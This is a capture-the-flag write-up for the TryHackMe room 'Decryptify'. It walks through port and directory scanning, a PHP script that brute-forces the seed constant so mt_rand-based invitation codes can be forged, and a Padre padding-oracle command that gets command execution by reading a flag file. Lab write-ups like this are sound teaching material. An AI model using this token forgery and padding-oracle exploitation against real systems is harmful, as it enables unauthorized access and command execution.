# TryHackMe — Decryptify

**Difficulty:** Medium  
**Target IP:** `10.129.134.50`  
**Attacker IP:** `192.168.135.167`  
**Operating System:** Linux  
**Main vulnerabilities:** Predictable token generation, weak cryptographic implementation, padding oracle, command execution

---

## 1. Introduction

In this write-up, I will walk through my exploitation of the **Decryptify** machine on TryHackMe.

The objective is to identify exposed services, investigate the web application, exploit weaknesses in its invitation-code generation mechanism, and eventually obtain command execution on the target system.

I approached this machine step by step, starting with network reconnaissance and moving towards web application analysis and exploitation.

---

## 2. Reconnaissance — Nmap

I started by performing a full TCP port scan to identify all exposed services and their versions.

```bash
nmap -sC -sV -T4 -p- 10.129.134.50
```

### Scan results

| Port | State | Service | Version |
|---|---|---|---|
| 22/tcp | Open | SSH | OpenSSH 8.2p1 |
| 1337/tcp | Open | HTTP | Apache 2.4.41 |

The scan revealed only two open ports:

- **22/tcp — SSH:** OpenSSH running on Ubuntu.
- **1337/tcp — HTTP:** An Apache web server hosting a login page titled *Decryptify*.

Since SSH did not immediately provide an obvious attack vector, I decided to focus on the web application.

---

## 3. Web Enumeration — Feroxbuster

I opened the web application on port `1337` and discovered a login page.

To identify potentially hidden files and directories, I used Feroxbuster with a SecLists wordlist.

```bash
feroxbuster -u http://10.129.134.50:1337/ \
-w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

### Interesting discoveries

The scan revealed several interesting endpoints:

| Endpoint | Status | Description |
|---|---|---|
| `/api.php` | 200 | API endpoint |
| `/js/api.js` | 200 | JavaScript API file |
| `/logs/` | 301 | Log directory |
| `/logs/app.log` | 200 | Application log file |

Two files immediately caught my attention:

- `/js/api.js`
- `/logs/app.log`

The JavaScript file could reveal information about how the application handles authentication, while the log file could contain sensitive information.

---

## 4. Analyzing the JavaScript and API

I started by inspecting:

```text
http://10.129.134.50:1337/js/api.js
```

The JavaScript code revealed an interesting function used by the application.

By inspecting the browser's developer console and executing the relevant JavaScript function, I was able to retrieve additional API-related information.

I then investigated `/api.php`.

### 4.1. Discovering the token generation mechanism

The API revealed how invitation codes were generated.

The application used the following PHP logic:

```php
function calculate_seed_value($email, $constant_value) {
    $email_length = strlen($email);
    $email_hex = hexdec(substr($email, 0, 8));
    $seed_value = hexdec($email_length + $constant_value + $email_hex);

    return $seed_value;
}

$seed_value = calculate_seed_value($email, $constant_value);

mt_srand($seed_value);
$random = mt_rand();

$invite_code = base64_encode($random);
```

The important detail here is the use of `mt_srand()` and `mt_rand()`.

These functions generate pseudorandom numbers, but they are not designed for cryptographic security.

Because the seed is calculated using predictable information, the generated invitation codes may be reproducible.

This gave me a potential attack vector: reverse-engineering the seed generation process.

---

## 5. Analyzing the Application Logs

During the Feroxbuster enumeration, I discovered:

```text
/logs/app.log
```

After inspecting the file, I found references to two users:

- `alpha@fake.thm`
- `hello@fake.thm`

The invitation code associated with `alpha@fake.thm` was visible in the logs, although this account had been deactivated.

However, the invitation code for `hello@fake.thm` was not directly available.

This information was useful because I now had a known invitation code that could help me recover the application's hidden constant value.

### 5.1. Recovering the constant value

I wrote a small PHP script to brute-force the possible constant values.

The idea was straightforward:

1. Decode the known invitation code from Base64.
2. Recalculate the seed using each possible constant value.
3. Initialize the pseudorandom number generator with that seed.
4. Compare the generated number with the decoded invitation code.
5. Stop when both values match.

Here is the script I used:

```php
<?php

function calculate_seed_value($email, $constant_value) {
    $email_length = strlen($email);
    $email_hex = hexdec(substr($email, 0, 8));

    $seed_value = hexdec($email_length + $constant_value + $email_hex);

    return $seed_value;
}

function reverse_constant_value($email, $invite_code) {

    // Step 1: Decode the Base64 invitation code
    $random_value = intval(base64_decode($invite_code));

    // Step 2: Calculate the email components
    $email_length = strlen($email);
    $email_hex = hexdec(substr($email, 0, 8));

    // Step 3: Brute-force possible constant values
    for ($constant_value = 0; $constant_value <= 1000000; $constant_value++) {

        $seed_value = hexdec(
            $email_length + $constant_value + $email_hex
        );

        mt_srand($seed_value);

        if (mt_rand() === $random_value) {
            return $constant_value;
        }
    }

    return "Constant value not found.";
}

// Known information
$email = "alpha@fake.thm";
$invite_code = "MTM0ODMzNzEyMg==";

// Recover the constant
$constant_value = reverse_constant_value($email, $invite_code);

echo "Recovered constant value: " . $constant_value . PHP_EOL;

?>
```

After running the script, I recovered the following value:

```text
99999
```

### 5.2. Generating a new invitation code

Now that I had recovered the constant value, I could reproduce the application's invitation-code generation process.

I reused the logic discovered in `/api.php`, replacing the email address and using the recovered constant.

This allowed me to generate a valid invitation code for the target account.

<details>
<summary>Recovered invitation code</summary>

```text
NDYxNTg*****
```

</details>

Using this invitation code, I was able to access the application and obtain the first flag.

<details>
<summary>First flag</summary>

```text
THM{CryptographyPw****}
```

</details>

---

## 6. Investigating the Dashboard — Padding Oracle

After gaining access to the application, I explored the dashboard and inspected its HTML source code.

I discovered a hidden field named `date`, containing a Base64-encoded value.

This immediately caught my attention.

When I tested the `date` parameter without providing a value, the application returned a padding-related error.

This suggested that the application might be vulnerable to a **Padding Oracle Attack**.

A padding oracle vulnerability can occur when an application reveals whether encrypted data has valid or invalid padding.

Such information can potentially be abused to manipulate encrypted data and, depending on the implementation, perform further attacks.

---

## 7. Exploitation with Padre

To investigate and exploit this vulnerability, I used **Padre**, a tool written in Go.

Repository:

https://github.com/glebarez/padre

I installed it using:

```bash
go install github.com/glebarez/padre@latest
```

Following the tool's usage instructions, I prepared the exploit with the target's session cookie and role value.

### 7.1. Preparing the exploit

The command I used was:

```bash
padre -cookie 'PHPSESSID=YOUR_SESSION_ID;role=YOUR_ROLE' \
-u 'http://10.129.134.50:1337/dashboard.php?date=$' \
-enc "cat /home/ubuntu/flag.txt"
```

**Important parameters:**

- `-cookie`: Supplies the session cookie and role value.
- `-u`: Specifies the vulnerable URL and the `date` parameter.
- `-enc`: Specifies the command I wanted to execute.

I replaced the placeholder values with the corresponding values from my authenticated session.

### 7.2. Retrieving the final flag

After executing the command, Padre generated the payload.

I then copied the generated output and placed it in the `date` parameter of the dashboard URL.

This allowed me to trigger the vulnerability and retrieve the contents of:

```text
/home/ubuntu/flag.txt
```

The final flag confirmed successful command execution on the target machine.

<details>
<summary>Final flag</summary>

```text
THM{GOT_COMMAND_EXECUTI****}
```

</details>

---

## 8. Conclusion

The Decryptify machine was an interesting challenge because it combined several weaknesses involving cryptography and web application security.

The most important lessons I learned were:

- **Weak pseudorandom number generation:** Using predictable seeds with `mt_srand()` can make generated tokens reproducible.
- **Information disclosure:** Exposed application logs can reveal sensitive information about users and authentication mechanisms.
- **Cryptographic implementation flaws:** Padding-related error messages can expose information that may lead to a Padding Oracle Attack.
- **Command execution:** Improper handling of encrypted input can potentially lead to severe consequences, including remote command execution.

This machine helped me improve my understanding of PHP, pseudorandom number generation, web enumeration, cryptographic vulnerabilities and exploitation techniques.

**Overall, Decryptify was a great opportunity to practice the transition from basic reconnaissance to deeper application analysis and exploitation.**

---

*Write-up by: L0L1EN*  
*Platform: TryHackMe*  
*Room: Decryptify*
